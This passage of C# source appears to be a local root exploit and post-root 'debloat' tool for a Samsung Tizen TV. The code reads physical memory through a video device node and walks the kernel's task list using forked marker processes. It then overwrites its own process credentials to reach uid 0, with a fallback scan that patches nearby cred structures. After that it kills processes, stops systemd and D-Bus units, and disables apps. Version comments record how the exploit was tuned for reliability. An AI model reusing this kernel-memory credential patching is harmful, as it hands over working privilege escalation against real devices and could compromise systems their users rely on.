                    if (pid == "1" || pid.Length == 0) continue;
                    bool numeric = true;
                    foreach (char c in pid) if (c < '0' || c > '9') { numeric = false; break; }
                    if (!numeric) continue;
                    string target;
                    try
                    {
                        var fi = new FileInfo(dir + "/exe");
                        target = fi.LinkTarget;
                    }
                    catch { continue; }
                    if (target == null) continue;
                    int cut = target.IndexOf(" (deleted)", StringComparison.Ordinal);
                    if (cut > 0) target = target.Substring(0, cut);
                    if (!want.Contains(target)) continue;
                    if (RunOk("kill -9 " + pid)) killed++;
                }
            }
            catch { }
        }

        // Bounded wait for the queued stops: a .socket/.path unit has no process
        // to kill, so only the job can take it down.  Ten dumps, 2 s apart; the
        // last parsed dump is the measurement the beacon reports.
        const string ListUnitsCmd = "systemctl list-units --all --no-legend --plain --full; echo __RC=$?";
        int activating = 0, listedActive = 0, listedUp = -1;
        string loopCheck = "failed";
        for (int i = 0; i < 10; i++)
        {
            if (i > 0) Thread.Sleep(2000);
            int a, la, lu;
            if (!ParseDump(Run(ListUnitsCmd), live, out loopCheck, out a, out la, out lu))
            {
                loopCheck = "failed";   // unreadable dump: never a clean number
                break;
            }
            activating = a; listedActive = la; listedUp = lu;
            if (lu == 0) break;
        }
        if (listedUp >= 0)
        {
            stopped = live.Count - listedUp;
            // A listed unit that is still active/activating after the window is
            // a real failure of this step, not a measurement artifact.
            fail += listedUp;
        }
        else Beacon("masks counters unverified (list-units failed)");

        // v50: stop the generated D-Bus activation units for the masked
        // services.  Without this the bus still advertises the name and a
        // kdbus call waits its full timeout (measured 3 s in hdmicec-service).
        // Do it after the service stop window: once the busname unit is dead
        // it stays dead, so calls fail fast until the next boot/payload start.
        bool busReadOk;
        var busNames = GeneratedBusNamesFor(new HashSet<string>(live), out busReadOk);
        int busLeft = 0;
        bool busCheckOk = true;
        if (!busReadOk)
        {
            fail++;
        }
        else if (busNames.Count > 0)
        {
            string busList = string.Join(" ", busNames);
            Run("systemctl --no-block stop " + busList);
            for (int i = 0; i < 10; i++)
            {
                Thread.Sleep(i == 0 ? 150 : 200);
                busLeft = ActiveUnitCount(busList, Run("systemctl is-active " + busList));
                if (busLeft < 0) { busCheckOk = false; break; }
                if (busLeft == 0) break;
            }
            if (busLeft < 0) fail++;
            else if (busLeft > 0) fail += busLeft;
        }
        else busLeft = 0;

        // Picture guard: the avocd new_home flag can be re-set by Samsung code
        // at any time, so one SetNewHome + verify is not enough - install the
        // persistent 30 s loop (tcc's proven form) as a transient unit.
        string newhome = "off";
        if (RunOk("dbus-send --system --dest=org.tizen.tv.avoc /org/tizen/tv/avoc " +
                  "org.tizen.tv.avoc.AvOutputControl.SetNewHome int32:0"))
        {
            string st = Run("dbus-send --system --print-reply --dest=org.tizen.tv.avoc " +
                            "/org/tizen/tv/avoc org.tizen.tv.avoc.AvOutputControl.CheckAutoMotionPlus" +
                            " | awk '/int32/{print $NF}'").Trim();
            // 1 = picture settings available; 0 = Samsung Home in front (Home
            // keeps motion processing off, so 0 is expected, not a failure);
            // empty = the verify call itself answered nothing.
            newhome = st.Length == 0 ? "unverified" : "set(" + st + ")";
        }
        else newhome = "dbus-fail";
        const string LoopCmd =
            "if systemctl is-active --quiet newhome-fix.service; then echo __ACTIVE; " +
            "elif systemctl start newhome-fix.service 2>/dev/null; then echo __STARTED; " +
            "elif systemd-run --unit=newhome-fix /usr/bin/awk 'BEGIN { while (1) { " +
            "system(\"dbus-send --system --dest=org.tizen.tv.avoc /org/tizen/tv/avoc " +
            "org.tizen.tv.avoc.AvOutputControl.SetNewHome int32:0\"); system(\"sleep 30\") } }'" +
            " >/dev/null 2>&1; then echo __STARTED; else echo __FAIL; fi";
        string loopOut = Run(LoopCmd);
        if (loopOut.Contains("__ACTIVE")) newhome += ",loop-active";
        else if (loopOut.Contains("__STARTED")) newhome += ",loop-started";
        else { newhome += ",loop-failed"; fail++; }

        // Restart-loop check (tcc's trap): a unit whose app is disabled keeps
        // restarting.  Only a LISTED unit activating is a failure - an idle boot
        // already has a couple of unrelated ones, so the global count is context
        // only.  An unreadable dump is loop-check=failed, never "no loops".
        // (The counts were taken by the bounded poll above, which uses the same
        // dump; that poll also decides `stopped`.)

        Beacon("masks=" + masks + " stopped=" + stopped + " killed=" + killed +
               " fail=" + fail + " missing=" + missing +
               " activating=" + activating + " listed-activating=" + listedActive +
               " loop-check=" + loopCheck + " newhome=" + newhome +
               " busnames=" + (!busReadOk ? "unreadable"
                             : !busCheckOk ? "unverified"
                             : busNames.Count + "/" + Math.Max(busLeft, 0)));
    }

    // v49: the app half of the debloat.  Cheap on a healthy boot - one
    // read-only sqlite query and a few sentinel stats; pkgcmd runs only for the
    // rows an update reset, and systemctl stop only for the sentinel-gated
    // units.  Anything unreadable is a beacon, never silence.
    struct SentinelRule { public string name; public string[] units; }

    static List<SentinelRule> ReadSentinelPolicy()
    {
        try
        {
            if (!File.Exists(SentinelList)) return null;
            var res = new List<SentinelRule>();
            foreach (string raw in File.ReadAllLines(SentinelList))
            {
                string s = raw.Trim();
                if (s.Length == 0 || s[0] == '#') continue;
                var tok = s.Split(new[] { ' ', '\t' }, StringSplitOptions.RemoveEmptyEntries);
                if (tok.Length == 0 || !BareName(tok[0])) continue;
                var units = new List<string>();
                bool ok = true;
                for (int i = 1; i < tok.Length; i++)
                {
                    if (!BareName(tok[i])) { ok = false; break; }
                    units.Add(tok[i]);
                }
                if (!ok) continue;
                var r = new SentinelRule();
                r.name = tok[0];
                r.units = units.ToArray();
                res.Add(r);
            }
            return res;
        }
        catch { return null; }
    }

    static string BuildAppQuery(string[] apps)
    {
        // ONE query for every listed id.  Ids are BareName-validated, so they
        // are safe to inline.  ".timeout 5000": pkgmgr can still hold the DB
        // early in a cold boot; without it the scan would fail once and skip
        // the repair until the next restart.
        var q = new System.Text.StringBuilder();
        q.Append("sqlite3 -readonly ").Append(PkgDb)
         .Append(" \".timeout 5000\" \"select app_id, app_disable from package_app_info where app_id in (");
        for (int i = 0; i < apps.Length; i++)
        {
            if (i > 0) q.Append(',');
            q.Append('\'').Append(apps[i]).Append('\'');
        }
        q.Append(");\"");
        return q.ToString();
    }

    static bool DbUnreadable(string dump)
    {
        // "sqlite3: not found" is the dangerous shape: sh prints that line and
        // an empty result, which must NOT read as "all 73 rows absent".
        return dump.Contains("Error") || dump.Contains("unable to open") ||
               dump.Contains("not found") || dump.Contains("No such file") ||
               dump.StartsWith("ERR ");
    }

    static void ParseAppRows(string dump, HashSet<string> present, List<string> notTrue)
    {
        foreach (string line in dump.Split('\n'))
        {
            int bar = line.LastIndexOf('|');
            if (bar <= 0) continue;
            string id = line.Substring(0, bar).Trim();
            string flag = line.Substring(bar + 1).Trim();
            present.Add(id);
            if (flag != "true") notTrue.Add(id);
        }
    }

    static void ReassertDebloatApps()
    {
        if (getuid() != 0) { Beacon("apps skip uid=" + getuid()); return; }
        if (!File.Exists(EnforceFile)) { Beacon("apps skip (not armed)"); return; }
        var apps = ReadPolicy(AppList);
        if (apps == null) { Beacon("apps skip (no " + AppList + ")"); return; }
        if (apps.Length == 0) { Beacon("apps skip (empty " + AppList + ")"); return; }

        // Sentinels FIRST: they do not depend on the package DB, so a DB
        // failure must not skip them (the 2026-11-12 reset removed one).
        int sentTotal = 0, sentPlanted = 0, stopped = 0, fail = 0;
        var sents = ReadSentinelPolicy();
        if (sents != null && sents.Count > 0)
        {
            try { Directory.CreateDirectory(SentinelDir); } catch { }
            foreach (var s in sents)
            {
                sentTotal++;
                string p = SentinelDir + "/" + s.name;
                if (!ExistsAt(p))
                {
                    if (RunOk("umask 022; : > " + p + " && chmod 644 " + p))
                        sentPlanted++;
                    else fail++;
                }
                foreach (string u in s.units)
                {
                    // Count only units that were actually up.  systemctl stop
                    // exits 0 on an already-inactive unit, and v42 learned that
                    // counting attempts hides the real state (the row/dump is
                    // the oracle, never the exit code).  An active unit that
                    // will not stop is a real failure, counted in fail.
                    if (RunOk("systemctl is-active --quiet " + u))
                    {
                        if (RunOk("systemctl stop " + u)) stopped++;
                        else fail++;
                    }
                }
            }
        }

        string query = BuildAppQuery(apps);
        string dump = Run(query);
        if (DbUnreadable(dump) || (!dump.Contains('|') && apps.Length > 0))
        {
            Beacon("apps fail (db unreadable) sentinels=" + sentPlanted + "/" + sentTotal +
                   " stopped=" + stopped);
            return;
        }

        var present = new HashSet<string>();
        var notTrue = new List<string>();
        ParseAppRows(dump, present, notTrue);
        int absent = 0;
        foreach (string id in apps) if (!present.Contains(id)) absent++;

        foreach (string id in notTrue)
            RunOk("ulimit -f unlimited 2>/dev/null; pkgcmd -D -t app -n " + id + " --global");

        // Re-read after the disables: the row is the oracle, never pkgcmd's
        // exit code (the rule apply.sh has enforced since v42).
        int stillNotTrue;
        string after = Run(query);
        if (DbUnreadable(after))
        {
            stillNotTrue = notTrue.Count;   // unverified: report the worst case
        }
        else
        {
            var p2 = new HashSet<string>();
            var nt2 = new List<string>();
            ParseAppRows(after, p2, nt2);
            stillNotTrue = nt2.Count;
        }
        int disabled = notTrue.Count - stillNotTrue;
        fail += stillNotTrue;

        Beacon("apps n=" + apps.Length + " missing=" + notTrue.Count +
               " disabled=" + disabled + " absent=" + absent + " fail=" + fail +
               " sentinels=" + sentPlanted + "/" + sentTotal + " stopped=" + stopped);
    }

    // Parse one `systemctl list-units --all --no-legend --plain --full` dump:
    //   UNIT  LOAD  ACTIVE  SUB  DESCRIPTION
    // Returns false when the dump itself is unusable (never a silent 0).
    static bool ParseDump(string dump, List<string> live, out string loopCheck,
                          out int activating, out int listedActivating, out int listedUp)
    {
        loopCheck = "failed"; activating = 0; listedActivating = 0; listedUp = 0;
        int rcAt = dump.LastIndexOf("__RC=", StringComparison.Ordinal);
        if (rcAt < 0 || !dump.Substring(rcAt + 5).Trim().StartsWith("0")) return false;
        loopCheck = "ok";
        foreach (string line in dump.Substring(0, rcAt).Split('\n'))
        {
            var f = line.Split(new[] { ' ', '\t' }, StringSplitOptions.RemoveEmptyEntries);
            if (f.Length < 3) continue;
            string state = f[2];
            bool up = state == "active" || state == "activating" || state == "deactivating";
            if (state == "activating") activating++;
            foreach (string u in live)
            {
                if (u != f[0]) continue;
                if (state == "activating") listedActivating++;
                if (up) listedUp++;
                break;
            }
        }
        return true;
    }

    static void Main()
    {
        AppDomain.CurrentDomain.UnhandledException += (s, e) => { };
        // v43: the PR_SET_NAME tag carries this run's pid, so a leftover PHYSRPT
        // task from an earlier AUL launch can never be mistaken for ours (the
        // constant "PHYSRPT1" made every launch look identical).
        _selfTag = TagFor("PHYSRPT", Environment.ProcessId);
        _selfTagBytes = Encoding.ASCII.GetBytes(_selfTag);
        prctl(15, _selfTag, 0, 0, 0);   // PR_SET_NAME on this thread

        Beacon("start uid=" + getuid() + " pid=" + Environment.ProcessId + ArtSuffix());
        try
        {
            _fd = -1;
            if (!OpenDevice(120000))
            {
                Beacon("fail open node after 120s=" + _fd + " errno=" + _openErrno);
                Thread.Sleep(30000);
                return;
            }
            Beacon("device " + _node + " fd=" + _fd);

            uint baseAddr = FindBase();
            if (baseAddr == 0) { Beacon("fail no kernel image"); CloseDevice(); Thread.Sleep(20000); return; }
            uint initVirt = LocateInit(baseAddr);
            if (initVirt == 0) { Beacon("fail no init_task"); CloseDevice(); Thread.Sleep(20000); return; }
            uint initPhys = V2P(initVirt);
            Beacon("kernel=" + baseAddr.ToString("x8") + " init_task=" + initVirt.ToString("x8"));

            var offs = TaskOffsets(initPhys, initVirt);
            if (offs.Count == 0) { Beacon("fail no task offsets"); CloseDevice(); Thread.Sleep(20000); return; }
            var sb = new StringBuilder();
            foreach (uint cand in offs) { if (sb.Length > 0) sb.Append(','); sb.Append(cand.ToString("x")); }
            Beacon("cand n=" + offs.Count + " offs=" + sb);

            // Second open of this boot, still the sole opener.  Attempt 1 of a
            // cold boot hunts on the same fd FindBase just thrashed; attempt 2
            // (new process) works.  Reopen here, not after fork().
            if (!ReopenVideo())
            {
                // Without the device every read fails; burning the rounds would
                // only delay the fresh-process relaunch that can fix it.
                Beacon("fail reopen " + _node + " errno=" + _openErrno +
                       " (exiting for a fresh process)");
                CloseDevice();
                Thread.Sleep(5000);
                return;
            }

            // fork() COPIES the cred, so patching the child never roots us -- the
            // child is only a landmark.  A pre-fork snapshot of existing
            // PHYRFORK tasks keeps us from latching onto an orphan from an
            // earlier AUL restart (that caused "child-patch=True uid=5001").
            // v43: the child's tag is "PHYRFORK"+hex(its pid), written in the
            // child into this pre-pinned buffer (no CLR allocations post-fork),
            // so the latch can accept the exact tag instead of "any new
            // PHYRFORK".  The snapshot stays as the second line of defence.
            byte[] childName = new byte[16];
            GCHandle childNamePin = GCHandle.Alloc(childName, GCHandleType.Pinned);
            int childNamePtr = childNamePin.AddrOfPinnedObject().ToInt32();
            byte[] selfTag = _selfTagBytes;
            uint child = 0, self = 0, childPu = 0xFFFFFFFF;

            // v9: AUL restarts this app about one second after it exits, and a
            // FRESH PROCESS was thought to fix a bad physmap window (v28 proved
            // it was really the seconds elapsed, not the restart).  Fast attempts
            // therefore still end in a fast-exit, but since v29 attempt 1 first
            // spends four rounds across the content-convergence window; only
            // after all four failures fall back to the long in-process backoff.
            // /tmp is tmpfs -> the counter resets each boot.
            int attempt = 1;
            try
            {
                if (File.Exists(TryFile))
                {
                    int prev;
                    if (int.TryParse(File.ReadAllText(TryFile).Trim(), out prev)) attempt = prev + 1;
                }
            }
            catch { }
            if (!WriteCounter(TryFile, attempt) && attempt <= 4)
            {
                // v48: the fast-exit budget cannot be counted, so do not take
                // the cheap exit path - a failed write would relaunch at the
                // same attempt forever.  Long mode costs one in-process hunt.
                attempt = 5;
            }
            bool fastMode = attempt <= 4;
            Beacon("attempt=" + attempt + (fastMode ? " (fast mode)" : " (long retry mode)"));

            // v8 kept, now as the fallback path: the direct real_parent pointer
            // needs no comm read, and in long mode the retries are spaced out.
            // v29: fast mode no longer exits after two rounds; the waits were
            // meant to keep attempt 1 alive across the content window.
            // v31 tried a 10 s last wait; its cold boot was WORSE (attempt 1 saw
            // a high unreadable parent page, attempts 2/3 got high creds too,
            // attempt 4 rooted at t=132 s).  The real failure is ADDRESS-
            // DEPENDENT, not time: every coherent read in the beacon log is
            // below 0xE0000000; 0/21 high creds ever read 5001, 0/81 successful
            // task pointers were high, while a low allocation read coherently
            // 1-2 s after fork.  Attempt 1 is an allocation lottery, and only a
            // fresh process re-rolls it.  v32 restores the shorter v30 rounds
            // and closes the fifth pass with attempt 2 as the floor.
            int[] backoffMs = fastMode
                ? new int[] { 0, 0, 5000, 5000 }
                : new int[] { 0, 0, 8000, 15000, 25000, 30000 };
            for (int round = 0; round < backoffMs.Length && getuid() != 0; round++)
            {
                if (backoffMs[round] > 0)
                {
                    Beacon("retry in " + backoffMs[round] / 1000 + "s");
                    Thread.Sleep(backoffMs[round]);
                }
                DropPages();              // pre-scan must see live orphans, not a cached list
                var pre = new HashSet<uint>();
                foreach (uint o in offs)
                {
                    uint h = initVirt + o;
                    uint cur;
                    try { cur = U32(ReadPhys(initPhys + o + 4, 4), 0); } catch { continue; }
                    for (int i = 0; i < 200; i++)
                    {
                        if (!Kptr(cur) || cur == h) break;
                        uint task = (cur - o) & 0xFFFFFFFF;
                        string nm;
                        try { nm = CStr(ReadPhys(V2P(task) + O_COMM, 16)); } catch { break; }
                        if (nm.StartsWith("PHYRFORK")) pre.Add(task);
                        try { cur = U32(ReadPhys(V2P(cur) + 4, 4), 0); } catch { break; }
                    }
                }
                Beacon("round=" + round + " pre=" + pre.Count);

                int pid = fork();
                if (pid == 0)
                {
                    // Raw syscalls only: this is post-fork managed code.  Closing
                    // the inherited device fd is essential - the parent's close()
                    // frees nothing while a landmark child still holds it, and the
                    // next AUL launch then sits in the 120 s open() retry (exactly
                    // what v9 fast-exit was meant to avoid).
                    if (_fd >= 0) syscall(6, _fd, 0, 0, 0, 0, 0);     // close(fd)
                    int cpid = syscall(20, 0, 0, 0, 0, 0, 0);         // getpid()
                    WriteTag(childName, "PHYRFORK", cpid);            // raw writes only
                    syscall(172, 15, childNamePtr, 0, 0, 0, 0);       // prctl(PR_SET_NAME)
                    usleep(120000000);                                // 120 s landmark
                    _exit(0);
                }
                if (pid < 0) { Beacon("fork failed " + pid); Thread.Sleep(1000); continue; }
                ChildPids.Add(pid);
                // What the child's comm must read: fork() returns the child's pid.
                string expectChild = TagFor("PHYRFORK", pid);
                ReapChildren();
                Thread.Sleep(700);        // let the child set its tag
                DropPages();              // see the kernel's post-fork writes

                var names = new StringBuilder();
                int seenFork = 0, skipOrphan = 0;
                uint lastPu = 0xFFFFFFFF;
                // Waiting longer cannot help when the list is unreadable: the walk either sees
                // the new landmark within a second or not at all. Fast mode therefore gives
                // up quickly and lets AUL relaunch a fresh process (fresh mmap) instead of
                // burning 20 s per round. The long fallback keeps the patient budget.
                var deadline = DateTime.UtcNow.AddSeconds(fastMode ? 3 : 20);
                // v43: which latch accepted the child, for the beacon.
                string tagHow = "none";
                // v44: per-poll, like seenFork/skipOrphan - the beacon reports
                // what the walk that produced the line saw, not a running total
                // that double-counts the same leftover on every poll.
                int staleTags = 0;
                // v44: accept rank (exact tag 3 > pid/tgid 2 > legacy prefix 1).
                // The walk is prev-chain order, unrelated to freshness, so only a
                // STRICTLY better rank may overwrite: v43 assigned `ours`/`self`
                // unconditionally, so a weaker accept visited later replaced an
                // exact one and the patch then used that task's cred.
                int oursRank = 0, selfRank = 0;
                int selfPid = Environment.ProcessId;
                while (DateTime.UtcNow < deadline)
                {
                    DropPages();
                    child = 0; self = 0;
                    seenFork = 0; skipOrphan = 0; staleTags = 0;
                    oursRank = 0; selfRank = 0;
                    uint ours = 0, maybe = 0, oursPu = 0xFFFFFFFF, maybePu = 0xFFFFFFFF;
                    lastPu = 0xFFFFFFFF;
                    foreach (uint o in offs)
                    {
                        uint h = initVirt + o;
                        uint cur;
                        try { cur = U32(ReadPhys(initPhys + o + 4, 4), 0); } catch { break; }
                        for (int i = 0; i < 200; i++)
                        {
                            if (!Kptr(cur) || cur == h) break;
                            uint task = (cur - o) & 0xFFFFFFFF;
                            string nm;
                            try { nm = CStr(ReadPhys(V2P(task) + O_COMM, 16)); } catch { break; }
                            if (nm.StartsWith("PHYRFORK") && !pre.Contains(task))
                            {
                                seenFork++;
                                uint pu = ChildParentUid(task);
                                lastPu = pu;
                                // v43: exact per-run tag first, then the pid/tgid
                                // check.  A leftover landmark from an earlier AUL
                                // launch carries neither, so it is REFUSED here
                                // instead of being patched (the stale-task family).
                                // v44: the pid read is tri-state, so only a TRUE
                                // read failure keeps the legacy parent-uid latch; a
                                // readable pid of zero (a freed task) or a different
                                // value is refused.  Ranked: never overwrite a
                                // better accept visited earlier in the chain.
                                int rank = 0;
                                if (nm == expectChild) rank = 3;
                                else
                                {
                                    PidRead pr = TaskPid(task, pid);
                                    if (pr == PidRead.Ours) rank = 2;
                                    else if (pr == PidRead.NotOurs)
                                    {
                                        staleTags++;      // readable, not this run's
                                    }
                                    else if (pu == 5001)
                                    {
                                        rank = 1;         // the only true read failure
                                    }
                                    else
                                    {
                                        skipOrphan++;
                                        // v23: any new landmark. v22 required pu 0 / unreadable
                                        // and missed the cold-boot child (pu was some other stale word).
                                        maybe = task;
                                        maybePu = pu;
                                    }
                                }
                                if (rank > oursRank)
                                {
                                    ours = task; oursPu = pu; oursRank = rank;
                                    tagHow = rank == 3 ? "exact" : (rank == 2 ? "pid" : "prefix");
                                }
                            }
                            // v44: the self accept is ranked too (exact per-run
                            // tag > our own pid/tgid > legacy PHYSRPT prefix), so
                            // a stale PHYSRPT task later in the chain cannot
                            // replace OUR task and get its cred patched.
                            if (nm == _selfTag)
                            {
                                if (selfRank < 3) { self = task; selfRank = 3; }
                            }
                            else if (nm.StartsWith("PHYSRPT"))
                            {
                                if (selfRank < 2 && TaskPid(task, selfPid) == PidRead.Ours)
                                { self = task; selfRank = 2; }
                                else if (selfRank < 1) { self = task; selfRank = 1; }
                            }
                            if (round == 0 && names.Length < 120) names.Append(nm).Append(',');
                            try { cur = U32(ReadPhys(V2P(cur) + 4, 4), 0); } catch { break; }
                        }
                    }
                    child = ours != 0 ? ours : maybe;
                    childPu = ours != 0 ? oursPu : maybePu;
                    if (child != 0) break;
                    Thread.Sleep(250);
                }
                Beacon("tail: " + names);
                if (child == 0)
                {
                    Beacon("fail no new PHYRFORK seen=" + seenFork +
                           " skip-orphan=" + skipOrphan + " stale-tag=" + staleTags +
                           " pu=" + lastPu.ToString("x"));
                    KillChildren();
                    Thread.Sleep(1000);
                    continue;
                }
                Beacon("child=" + child.ToString("x8") + " self=" + self.ToString("x8") +
                       " pu=" + UidWord(childPu) + " tag=" + tagHow +
                       " stale=" + staleTags);

                if (self != 0)
                {
                    uint sc = 0, sr = 0;
                    try { sc = U32(ReadPhys(V2P(self) + O_CRED, 4), 0); } catch { }
                    try { sr = U32(ReadPhys(V2P(self) + O_REAL, 4), 0); } catch { }
                    Beacon("self cred=" + sc.ToString("x8") + " real=" + sr.ToString("x8"));
                    // v43: only a consistent pair (cred == real_cred) is ours.
                    if (SameCredPair(sc, sr) && CredUid(sc) == 5001) PatchCred(sc);
                    else if (CredUid(sc) == 5001 || CredUid(sr) == 5001)
                        Beacon("skip cred!=real self c=" + sc.ToString("x8") +
                               " r=" + sr.ToString("x8"));
                    Beacon("self-patch uid=" + getuid());
                }

                // Direct parent pointer.  fork() stores the forking task in
                // child->real_parent (0x2F0) and ->parent (0x2F4); that task is
                // *us*, so no comm lookup is involved.  This survives the window
                // where every comm/scan read comes back stale (the v7 failure:
                // "child=... self=00000000").
                if (getuid() != 0)
                {
                    uint[] parentOffs = { 0x2F0, 0x2F4 };
                    // Stale uid-0 on the parent cred is why v21 skipped the child.
                    // We latched it; re-read a few times so PatchCred sees 5001.
                    // v28: if no kptr cred/real is EVER seen in the first three
                    // retries, the pointer line itself reads dead-stable stale
                    // (v27 cold boot: cred=00000000 for 20 s) - stop re-reading
                    // it and hand over to the content scan below.
                    bool sawKptr = false;
                    // v33: a high task/cred read is not a timing problem. If the
                    // parent task or its cred lives at/above 0xE0000000, video40
                    // cannot read it coherently (0/21 high creds across the cold
                    // boots); more rounds/waits only delay the fresh-process
                    // re-roll.  sawLow keeps a low-but-write-failed cred on the
                    // normal retry/scan path.
                    bool sawLow = false, highAlloc = false;
                    uint highParent = 0, highCred = 0, highReal = 0;
                    // latch the FIRST junk sample: later zero reads must not
                    // erase the evidence of which words were junk
                    bool highJunk = false;
                    uint junkCred = 0, junkReal = 0;
                    for (int pr = 0; pr < 8 && getuid() != 0; pr++)
                    {
                        DropPages();
                        // Control read: the child's OWN cred is a fork-fresh page
                        // (like its comm, which the walk proved coherent).  If
                        // cuid reads 5001 while the parent-side probes do not,
                        // the stale read is specific to the running parent's
                        // pages.  The child cred is a fork() COPY - never patched.
                        uint cc = 0, cu = 0xFFFFFFFF;
                        try { cc = U32(ReadPhys(V2P(child) + O_CRED, 4), 0); } catch { }
                        if (Kptr(cc)) cu = CredUid(cc);
                        foreach (uint po in parentOffs)
                        {
                            uint parent = 0, cred = 0, real = 0;
                            try { parent = U32(ReadPhys(V2P(child) + po, 4), 0); } catch { }
                            if (Kptr(parent) && parent != child)
                            {
                                try { cred = U32(ReadPhys(V2P(parent) + O_CRED, 4), 0); } catch { }
                                try { real = U32(ReadPhys(V2P(parent) + O_REAL, 4), 0); } catch { }
                            }
                            if (Kptr(cred) || Kptr(real)) sawKptr = true;
                            // A high parent page is exactly the half video40
                            // cannot read: cred/real are junk there.  Never let
                            // that junk veto the gate via sawLow (a junk word in
                            // 0xC0000000..0xDFFFFFFF used to look like a low
                            // cred).  When the parent is low, keep sawLow as the
                            // "readable but not patched" signal.
                            bool parentHigh = Kptr(parent) && parent >= 0xE0000000;
                            if (parentHigh)
                            {
                                highAlloc = true;
                                highParent = parent;
                                // log both words actually read, even if they are
                                // not pointers; junk=1 marks the C0..DF window
                                // that used to veto the gate via sawLow
                                highCred = cred;
                                highReal = real;
                                if (!highJunk &&
                                    ((Kptr(cred) && cred < 0xE0000000) ||
                                     (Kptr(real) && real < 0xE0000000)))
                                {
                                    highJunk = true;
                                    junkCred = cred;
                                    junkReal = real;
                                }
                            }
                            if (!parentHigh && Kptr(cred))
                            {
                                if (cred >= 0xE0000000)
                                {
                                    highAlloc = true; highParent = parent;
                                    highCred = cred; highReal = real;
                                }
                                else sawLow = true;
                            }
                            if (!parentHigh && Kptr(real))
                            {
                                if (real >= 0xE0000000)
                                {
                                    highAlloc = true; highParent = parent;
                                    highReal = real;
                                    if (highCred == 0) highCred = cred;
                                }
                                else sawLow = true;
                            }
                            uint u = CredUid(cred);
                            // v43: a consistent pair is the precondition.  The old
                            // code patched cred and real_cred independently, which
                            // could write a cred whose real_cred was a different
                            // (stale/foreign) object - the direct-parent probe is a
                            // pointer read, and one stale word is enough to make the
                            // pair disagree.
                            bool pairOk = SameCredPair(cred, real);
                            if (u == 5001 && pairOk)
                            {
                                Beacon("direct-parent+" + po.ToString("x") + "=" +
                                       parent.ToString("x8") + " cred=" + cred.ToString("x8"));
                                if (!PatchCred(cred) && getuid() != 0)
                                    Beacon("direct-patch-fail po=" + po.ToString("x") +
                                           " cred=" + cred.ToString("x8"));
                            }
                            else if (u == 5001 || CredUid(real) == 5001)
                            {
                                Beacon("skip cred!=real po=" + po.ToString("x") +
                                       " c=" + cred.ToString("x8") +
                                       " r=" + real.ToString("x8"));
                            }
                            // Fifth-pass diagnostic, silent on success: WHICH read
                            // is stale on a cold-boot attempt 1?  uid 0 = stale
                            // zeros, a number = stale word, unread = cred pointer
                            // not a kptr or the cred page unreadable, 5001 = the
                            // gate OPENED but the write did not stick.  With a
                            // kptr cred: plain= is the same uid through a plain
                            // mmap (different VA geometry), head= the first 18
                            // bytes at cred (stale pointer vs stale content),
                            // map=/pva= the two mapping VAs.  WITHOUT a kptr cred
                            // (v27 cold boot): pplain=/ppva= plain-read the
                            // POINTER word itself, phead= hexes the parent page
                            // around cred/real_cred (+0x3F0..+0x406), pmap= the
                            // window VA of that page.  The sim twin is
                            // direct_parent_patch in tools/sim_rpc.py.
                            if (getuid() != 0 && u != 5001 && (pr == 0 || pr == 7))
                            {
                                string extra;
                                if (Kptr(cred))
                                {
                                    uint plain = ReadPhysPlainU32(V2P(cred) + 4, out IntPtr pva);
                                    extra = " plain=" + UidWord(plain) +
                                            " head=" + HexHead(V2P(cred), 18) +
                                            " map=" + MapVa(V2P(cred)) +
                                            " pva=" + pva.ToString("x8");
                                }
                                else
                                {
                                    uint pplain = 0xFFFFFFFF;
                                    IntPtr ppva = IntPtr.Zero;
                                    if (Kptr(parent))
                                        pplain = ReadPhysPlainU32(V2P(parent) + O_CRED, out ppva);
                                    extra = " pplain=" + UidWord(pplain) +
                                            " phead=" + (Kptr(parent) ? HexHead(V2P(parent) + 0x3F0, 24) : "-") +
                                            " pmap=" + (Kptr(parent) ? MapVa(V2P(parent) + O_CRED) : "-") +
                                            " ppva=" + (Kptr(parent) ? ppva.ToString("x8") : "-");
                                }
                                Beacon("direct-probe pr=" + pr + " po=" + po.ToString("x") +
                                       " parent=" + parent.ToString("x8") +
                                       " cred=" + cred.ToString("x8") +
                                       " uid=" + UidWord(u) + extra +
                                       " ccred=" + cc.ToString("x8") + " cuid=" + UidWord(cu));
                            }
                            if (getuid() == 0) break;
                        }
                        if (getuid() == 0) break;
                        if (pr == 2 && !sawKptr) break;
                        Thread.Sleep(250);
                    }
                    // v33: fast-exit on an unreadable high allocation instead of
                    // spending the waits/scan; AUL's relaunch is the allocation
                    // re-roll.  Only fast mode: long mode must not loop exits.
                    if (highAlloc && !sawLow && fastMode && getuid() != 0)
                    {
                        uint logCred = highJunk ? junkCred : highCred;
                        // v38: one read-only high-scan beacon before the exit -
                        // it answers whether the translated parent page is the
                        // parent task or a wrong frame (see HighAllocProbe).
                        HighAllocProbe(child, highParent, logCred);
                        uint logReal = highJunk ? junkReal : highReal;
                        Beacon("high-alloc parent=" + highParent.ToString("x8") +
                               " cred=" + logCred.ToString("x8") +
                               " real=" + logReal.ToString("x8") +
                               " junk=" + (highJunk ? 1 : 0) + " fast-exit");
                        break;
                    }
                    if (getuid() == 0) Beacon("direct-patch uid=0");
                }

                // v28 fallback for the state the v27 cold boot proved: the
                // direct-parent chain dies when OUR OWN task's cred-pointer line
                // reads stale, while cred PAGES read coherently (cuid=5001) and
                // the child's cred is a fork copy of ours from the same cred_jar.
                // Find our cred by CONTENT near the child's cred page.  Skipped
                // when cred pages read stale too (cuid != 5001): the scan would
                // only patch neighbours for nothing.
                // v30: only in a round that follows a wait.  An early scan runs
                // inside the ~15-20 s content window, misses (v28: patched=4,
                // ours still stale), and spends the process-wide 8-cred budget
                // before the post-window round that can actually see ours.
                if (getuid() != 0 && backoffMs[round] > 0)
                {
                    DropPages();
                    uint cc2 = 0;
                    try { cc2 = U32(ReadPhys(V2P(child) + O_CRED, 4), 0); } catch { }
                    if (Kptr(cc2) && CredUid(cc2) == 5001)
                    {
                        if (CredScanNear(cc2, out int scanned))
                            Beacon("cred-scan ROOT patched=" + scanned +
                                   " total=" + _scanPatched);
                        else
                            Beacon("cred-scan miss patched=" + scanned +
                                   " total=" + _scanPatched);
                    }
                    else
                    {
                        Beacon("cred-scan skip anchor=" + cc2.ToString("x8") +
                               " cuid=" + UidWord(Kptr(cc2) ? CredUid(cc2) : 0xFFFFFFFF));
                    }
                }

                // Parent pointer from the landmark -> our task -> our cred.
                // v29: the PHYSRPT scan never fired on a stale attempt 1 (the
                // parent's comm is stale on exactly those attempts, and when
                // comms are coherent the direct-parent path works anyway), so
                // fast mode spends less time here.
                int scanTries = fastMode ? 2 : 20;
                for (int t = 0; t < scanTries && getuid() != 0; t++)
                {
                    uint parent = 0;
                    try
